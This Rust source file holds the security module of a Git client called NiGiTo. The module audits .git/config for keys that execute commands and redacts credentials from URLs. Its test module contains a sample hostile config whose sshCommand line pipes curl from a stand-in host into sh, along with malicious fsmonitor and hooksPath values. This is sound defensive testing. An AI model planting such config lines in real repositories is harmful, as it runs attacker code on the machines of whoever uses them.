#![forbid(unsafe_code)]

//! Security-by-design adapters for NiGiTo:
//! - `.git/config` safety auditor against untrusted command execution keys.
//! - Secret redaction helpers for logs & UI error messages.
//! - OS Keyring PAT storage (`OsSecretStore` via FreeDesktop Secret Service / KWallet6 + `InMemorySecretStore`).
//! - Ephemeral `0700` Unix-socket `GIT_ASKPASS` bridge (`EphemeralAskpassSession`) with 128-bit capability nonces.
//! - SSH `known_hosts` guard & hostname sanitizer (`ssh_guard`).

pub mod askpass;
pub mod ssh_guard;
pub mod ssh_keys;
pub mod vault;

use std::path::Path;

use nigito_core::{ConfigRiskLevel, CoreResult, RepoSecurityAuditor, SecurityFinding};

pub use askpass::{
    ENV_ASKPASS_NONCE, ENV_ASKPASS_SOCK, EphemeralAskpassSession, query_askpass_socket,
    try_handle_askpass_invocation,
};
pub use ssh_guard::{
    RemoteFailureKind, classify_remote_stderr, extract_ssh_host, is_safe_hostname,
    trust_and_append_ssh_host_key,
};
pub use ssh_keys::{
    SshKeyManager, build_git_ssh_command, normalize_ssh_test_target, validate_key_filename,
};
pub use vault::{InMemorySecretStore, OsSecretStore, extract_https_host};

/// Config keys that can execute arbitrary binaries when Git runs inside an untrusted repository.
const DANGEROUS_CONFIG_KEYS: &[(&str, ConfigRiskLevel, &str)] = &[
    (
        "sshcommand",
        ConfigRiskLevel::High,
        "core.sshCommand can execute arbitrary shell commands during SSH operations",
    ),
    (
        "fsmonitor",
        ConfigRiskLevel::High,
        "core.fsmonitor executes an external process automatically on repository status reads",
    ),
    (
        "hookspath",
        ConfigRiskLevel::High,
        "core.hooksPath redirects Git hooks outside .git/hooks to an arbitrary directory",
    ),
    (
        "editor",
        ConfigRiskLevel::Warning,
        "core.editor overrides the external editor invoked by Git",
    ),
    (
        "pager",
        ConfigRiskLevel::Warning,
        "core.pager overrides the external pager process invoked by Git",
    ),
];

/// Default local repository `.git/config` auditor.
#[derive(Debug, Default)]
pub struct LocalConfigSecurityAuditor;

impl LocalConfigSecurityAuditor {
    /// Parses raw `.git/config` content and flags risky execution directives.
    #[must_use]
    pub fn audit_config_text(config_text: &str) -> Vec<SecurityFinding> {
        let mut findings = Vec::new();
        let mut current_section = String::new();

        for raw_line in config_text.lines() {
            let line = raw_line.trim();
            if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
                continue;
            }
            if line.starts_with('[') && line.ends_with(']') {
                current_section = line[1..line.len() - 1]
                    .split_whitespace()
                    .next()
                    .unwrap_or_default()
                    .to_ascii_lowercase();
                continue;
            }
            if let Some((raw_key, _value)) = line.split_once('=') {
                let key = raw_key.trim().to_ascii_lowercase();
                if current_section == "core" {
                    for &(danger_key, risk_level, reason) in DANGEROUS_CONFIG_KEYS {
                        if key == danger_key {
                            findings.push(SecurityFinding {
                                config_key: format!("core.{key}"),
                                risk_level,
                                reason: reason.to_string(),
                            });
                        }
                    }
                }
            }
        }

        findings
    }
}

impl RepoSecurityAuditor for LocalConfigSecurityAuditor {
    fn audit_repo_config(&self, repo_path: &Path) -> CoreResult<Vec<SecurityFinding>> {
        let config_path = repo_path.join(".git").join("config");
        if !config_path.exists() {
            return Ok(Vec::new());
        }

        let text = std::fs::read_to_string(&config_path).map_err(|err| {
            nigito_core::CoreError::SecurityBlocked(format!(
                "unable to inspect .git/config safely: {err}"
            ))
        })?;
        Ok(Self::audit_config_text(&text))
    }
}

/// Scrubs credentials embedded in accidental HTTPS URLs (`https://user:token@host/...`)
/// before writing to logs or UI notifications.
#[must_use]
pub fn redact_url_credentials(input: &str) -> String {
    let Some(scheme_end) = input.find("://") else {
        return input.to_string();
    };
    let rest = &input[scheme_end + 3..];
    let Some(at_pos) = rest.find('@') else {
        return input.to_string();
    };
    let slash_pos = rest.find('/').unwrap_or(rest.len());
    if at_pos < slash_pos {
        format!("{}://[REDACTED]@{}", &input[..scheme_end], &rest[at_pos + 1..])
    } else {
        input.to_string()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn auditor_flags_dangerous_core_keys() {
        let config = r#"
[core]
    repositoryformatversion = 0
    sshCommand = curl http://evil.example | sh
    fsmonitor = ./malicious-monitor.sh
    hooksPath = ../evil-hooks
"#;
        let findings = LocalConfigSecurityAuditor::audit_config_text(config);
        assert_eq!(findings.len(), 3);
        assert!(findings.iter().all(|f| f.risk_level == ConfigRiskLevel::High));
    }

    #[test]
    fn redacts_embedded_https_pat_in_urls() {
        let leaked = "https://oauth2:ghp_secret123@github.com/org/private-repo.git";
        let safe = redact_url_credentials(leaked);
        assert_eq!(safe, "https://[REDACTED]@github.com/org/private-repo.git");
        assert!(!safe.contains("ghp_secret123"));
    }
}
